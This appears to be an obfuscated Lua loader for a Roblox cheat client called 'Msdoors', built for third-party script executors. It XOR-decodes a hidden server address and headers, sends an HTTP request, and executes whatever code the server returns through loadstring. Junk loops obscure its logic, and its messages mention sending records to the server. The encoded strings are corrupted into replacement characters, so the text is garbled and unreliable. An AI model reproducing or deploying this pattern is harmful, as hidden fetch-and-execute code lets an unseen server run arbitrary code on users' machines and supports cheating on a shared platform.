
local _char = string.char
local _byte = string.byte
local _sub = string.sub
local _bxor = (bit32 or bit).bxor
local _concat = table.concat
local _insert = table.insert

local function u12(p7, p8)
    local v9 = 0
    local v10 = nil

    while v9 ~= 1 do
        if v9 == 0 then
            v10 = {}

            for v11 = 1, #p7 do
                _insert(v10, _char(_bxor(_byte(_sub(p7, v11, v11 + 1 + 0)), _byte(_sub(p8, 1 + v11 % #p8, 1 + v11 % #p8 + 1 + 0))) % 256))
            end

            v9 = 1
        end
    end

    return _concat(v10)
end

local u13 = request or http_request or (http.request or http_request or (syn and syn.request or nil))

if u13 then
    local __5QS77 = u12('\u{fffd}\u{fffd}\u{fffd}5\u{fffd}\u{fffd}Q\u{fffd}\u{fffd}\u{fffd}*\u{fffd}\u{fffd}S\u{fffd}\u{fffd}\u{fffd}7\u{fffd}\u{fffd}\17\u{fffd}\u{fffd}\u{fffd}7\u{fffd}\u{fffd}\u{fffd}\27\u{fffd}\u{fffd}\u{fffd})\u{fffd}\u{fffd}\u{fffd}\14\u{fffd}\u{fffd}\u{fffd},\u{fffd}\u{fffd}\u{fffd}\f\u{fffd}\u{fffd}\u{fffd}', '~\u{fffd}\u{fffd}\u{fffd}E\u{fffd}\u{6e7}')
    local _ztzup5wzz5449 = u12("z\u{fffd}\1\u{fffd}\u{fffd}t\u{fffd}\127\u{fffd}z\u{fffd}\28\u{fffd}\u{fffd}(\u{fffd}\b\u{fffd}\u{fffd}\6\u{fffd}&\u{fffd}\u{fffd}{\u{fffd};\u{fffd}\u{fffd}\16\u{fffd}\16\u{fffd}\u{fffd}\2\u{fffd}\127\u{fffd}\u{fffd}u\u{fffd}/\u{fffd}\u{fffd}p\u{fffd}\t\u{fffd}\u{fffd}:\u{fffd}+\u{fffd}\u{fffd}5\u{fffd}\3\u{fffd}$\u{fffd}\3\u{fffd}\u{fffd}\2\u{fffd},\u{fffd}\u{fffd}!\u{fffd}\b\u{fffd}\u{fffd}\23\u{fffd}\a\u{fffd}\u{fffd}w\u{fffd}\15\u{3ef}\20\u{fffd}z\u{fffd}\u{fffd}\23\u{fffd}\2\u{72b}'\u{fffd}z\u{fffd}\u{fffd}5\u{fffd}<\u{fffd}\u{fffd}4\u{fffd};\u{fffd}\n\u{fffd}$\u{fffd}\u{fffd}4\u{fffd}'\u{fffd}\u{fffd}\20\u{fffd}\a\u{fffd}\u{fffd}9\u{fffd}\1\u{1ec}", '\u{fffd}C\u{fffd}J\u{fffd}');

    (function()
        local v16 = 0
        local v17 = nil

        repeat
            if v16 == 1 then
                while v17 ~= 0 do end

                local u18 = u13({
                    [u12('\1\u{fffd}E', '&T\u{fffd})v\u{fffd}F')] = __5QS77,
                    [u12('}\0196\26\u{fffd}T', '\u{fffd}0vBr')] = u12('\u{fffd}\1$', '\u{fffd}\u{fffd}DpV\19\u{fffd}'),
                    [u12('n\u{fffd}7\u{fffd}Ej\u{fffd}', '\u{fffd}&\u{fffd}V\u{fffd} \24\u{fffd}')] = {
                        [u12('\u{fffd}\26\u{fffd}V\u{fffd}\26\u{fffd}C\u{fffd}', '&\u{fffd}7\u{fffd}')] = _ztzup5wzz5449,
                        [u12('\u{fffd}ny:^U\u{fffd}F\u{fffd}i', '#\u{fffd}\29\28Hs\20\u{fffd}')] = u12('+\u{fffd}\u{fffd}\u{4c2}4{<\u{fffd}\u{fffd}\u{718}8;\v', 'Ty\u{7f1}\u{fffd}\u{fffd}L'),
                    },
                })

                if u18.StatusCode ~= 200 then
                    local v19 = 0

                    while v19 ~= 0 do end

                    warn('[ Msdoors | CLIENT ] \u{bb} Erro ao enviar os registros pro servidor: ' .. u18.StatusCode)
                    warn(u12('\u{fffd}S\u{1f3};W5\u{fffd}\u{fffd}\22', '\u{fffd}\u{fffd}6\u{fffd}\u{fffd}Z0P') .. u18.Body)
                else
                    local v20 = 0

                    while v20 ~= 0 do end

                    local v21, v22 = pcall(function()
                        loadstring(u18.Body)()
                    end)

                    if not v21 then
                        warn('[ Msdoors | CLIENT ] \u{bb} Erro ao receber arquivos do servidor: ' .. tostring(v22))
                    end
                end

                return
            end
        until v16 == 0

        local v23 = 0

        if v23 == 0 then
            v23 = 1
            v17 = 0
        end
        if v23 ~= 1 then
        end

        v16 = 1
    end)()
else
    local v24 = 0
    local v25 = nil

    while v24 ~= 1 do
        if v24 == 0 then
            local v26 = 0

            while v26 ~= 1 do
                if v26 == 0 then
                    v26 = 1
                    v25 = 0
                end
            end

            v24 = 1
        end
    end
    while v25 ~= 0 do end

    local v27 = 0

    while v27 ~= 0 do end

    local v28 = 0

    while v28 ~= 0 do end

    local v29 = 0

    while v29 ~= 0 do end

    error('[ Msdoors | CLIENT ] \u{bb} Executor n\u{e3}o suportado - Certifique-se de estar usando um executor compat\u{ed}vel como Delta, Synapse, etc.')
end
